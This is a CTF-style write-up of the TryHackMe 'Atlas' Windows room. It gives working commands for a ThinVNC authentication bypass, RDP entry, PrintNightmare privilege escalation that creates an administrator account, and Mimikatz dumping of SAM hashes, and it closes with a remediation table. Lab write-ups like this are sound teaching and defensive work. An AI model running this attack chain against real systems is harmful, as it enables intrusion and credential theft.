# TryHackMe — Atlas

**Platform:** TryHackMe
**Difficulty:** Easy / Beginner
**OS:** Windows
**Target IP:** 10.10.9.110 *(THM-assigned, changes per deployment)*
**Skills:** ThinVNC authentication bypass (CVE-2019-17662), RDP access, PrintNightmare (CVE-2021-1675) local privilege escalation, Mimikatz credential dumping

> TryHackMe's rules permit writeups for rooms (unlike some platforms, THM does not require a room to be "retired" first), but this writeup redacts flag-equivalent credentials and leaves the final hash dump abbreviated, in keeping with good writeup etiquette so it teaches the method without handing over room answers directly.

## Summary

Atlas is a beginner-friendly Windows room designed to walk through a simple, complete Windows attack chain end to end. An exposed ThinVNC web service is vulnerable to a known authentication bypass that leaks valid account credentials, enabling RDP access. From inside an RDP session, a locally-run PowerShell implementation of the **PrintNightmare** vulnerability is used to create a new local administrator account. From there, Mimikatz is used to extract every local account's password hash from the SAM database.

## Enumeration

### Nmap

```
3389/tcp open  ms-wbt-server (RDP)
8080/tcp open  http
```

### Fingerprinting Port 8080

```bash
curl -v 10.10.9.110:8080
```

The response headers (`WWW-Authenticate: Digest realm="ThinVNC"...`) identified the service as **ThinVNC**, a lightweight, web-based VNC server.

## Initial Access

### CVE-2019-17662 — ThinVNC Authentication Bypass

ThinVNC 1.0b1 stores its authentication credentials in **cleartext** inside a configuration file, `ThinVnc.ini`. Due to a path traversal flaw, this file can be retrieved **without authenticating** at all — bypassing the login requirement entirely and exposing the plaintext credentials used to protect the service.

Searching for a public exploit:

```bash
searchsploit thinvnc
```

A maintained, working proof-of-concept exists on GitHub (the original Exploit-DB version has known issues):

```bash
git clone https://github.com/MuirlandOracle/CVE-2019-17662.git
cd CVE-2019-17662
chmod +x CVE-2019-17662.py
./CVE-2019-17662.py 10.10.9.110 8080
```

Running the exploit retrieved valid credentials directly from the vulnerable configuration file:

```
Atlas : [REDACTED]
```

### RDP Access

The recovered credentials were valid for both the ThinVNC web interface and standard Windows RDP:

```bash
xfreerdp /v:10.10.9.110 /u:Atlas /p:'[REDACTED]' /cert:ignore +clipboard /dynamic-resolution /drive:share,/tmp
```

The `/drive:share,/tmp` flag mounted the attacker's local `/tmp` directory inside the RDP session as a shared drive (`\\tsclient\share`), making it trivial to transfer further tools into the target without a separate file transfer step.

## Privilege Escalation

### CVE-2021-1675 / CVE-2021-34527 — PrintNightmare

The target was identified as vulnerable to **PrintNightmare**, a critical vulnerability in the Windows Print Spooler service that allows a low-privileged local (or, in some configurations, remote) user to load an arbitrary, attacker-supplied printer driver DLL, which executes with **SYSTEM** privileges due to a flaw in how the spooler service validates driver installation requests.

A PowerShell implementation of the exploit (by Caleb Stewart and John Hammond) was cloned into the attacker's shared `/tmp` directory — making it immediately available inside the RDP session via the mounted drive:

```bash
git clone https://github.com/calebstewart/CVE-2021-1675
```

Inside the RDP session, the script was imported and run directly from the shared path:

```powershell
. \\tsclient\share\CVE-2021-1675\CVE-2021-1675.ps1
Invoke-Nightmare
```

By default, the exploit creates a new local user and adds it to the local Administrators group:

```
adm1n : P@ssw0rd
```

### Elevating to an Administrative Shell

With the new administrator account created, an elevated PowerShell/cmd session was spawned using its credentials:

```powershell
Start-Process powershell 'Start-Process cmd -Verb RunAs' -Credential adm1n
```

Confirming elevated group membership:

```powershell
whoami /groups
```

### Dumping Credentials with Mimikatz

Mimikatz was transferred to the target the same way (via the shared `/tmp` drive) and run from the elevated shell:

```
\\tsclient\share\x64\mimikatz.exe
```

Within Mimikatz, privileges were elevated before dumping the local SAM database:

```
privilege::debug
token::elevate
lsadump::sam
```

This dumped NTLM hashes for every local account on the machine, demonstrating full local compromise and credential exposure.

## Key Takeaways & Remediation

| Vulnerability | Root Cause | Fix |
|---|---|---|
| CVE-2019-17662 (ThinVNC auth bypass) | Cleartext credentials stored in a config file retrievable via path traversal, bypassing authentication entirely | Retire ThinVNC (abandoned/unmaintained software) in favor of an actively maintained remote access solution; never store credentials in cleartext in a web-accessible configuration file |
| CVE-2021-1675 / PrintNightmare | Unpatched Windows Print Spooler service vulnerable to arbitrary driver loading with SYSTEM privileges | Apply Microsoft's PrintNightmare security updates; disable the Print Spooler service entirely on systems that don't need print functionality, especially servers |
| Unrestricted Mimikatz execution | No endpoint protection or credential-guard mitigation prevented in-memory/SAM credential extraction | Enable Credential Guard and LSA protection; deploy EDR/antivirus capable of detecting Mimikatz-style credential dumping behavior; apply the principle of least privilege so a single compromised account doesn't expose every local credential |

## Tools Used

- `nmap` — port/service scanning
- `curl` — service fingerprinting
- `searchsploit` — vulnerability research
- [`CVE-2019-17662`](https://github.com/MuirlandOracle/CVE-2019-17662) (MuirlandOracle) — ThinVNC authentication bypass
- `xfreerdp` — RDP access with shared drive mounting
- [`CVE-2021-1675`](https://github.com/calebstewart/CVE-2021-1675) (Caleb Stewart / John Hammond) — PrintNightmare local privilege escalation
- Mimikatz — credential/hash dumping
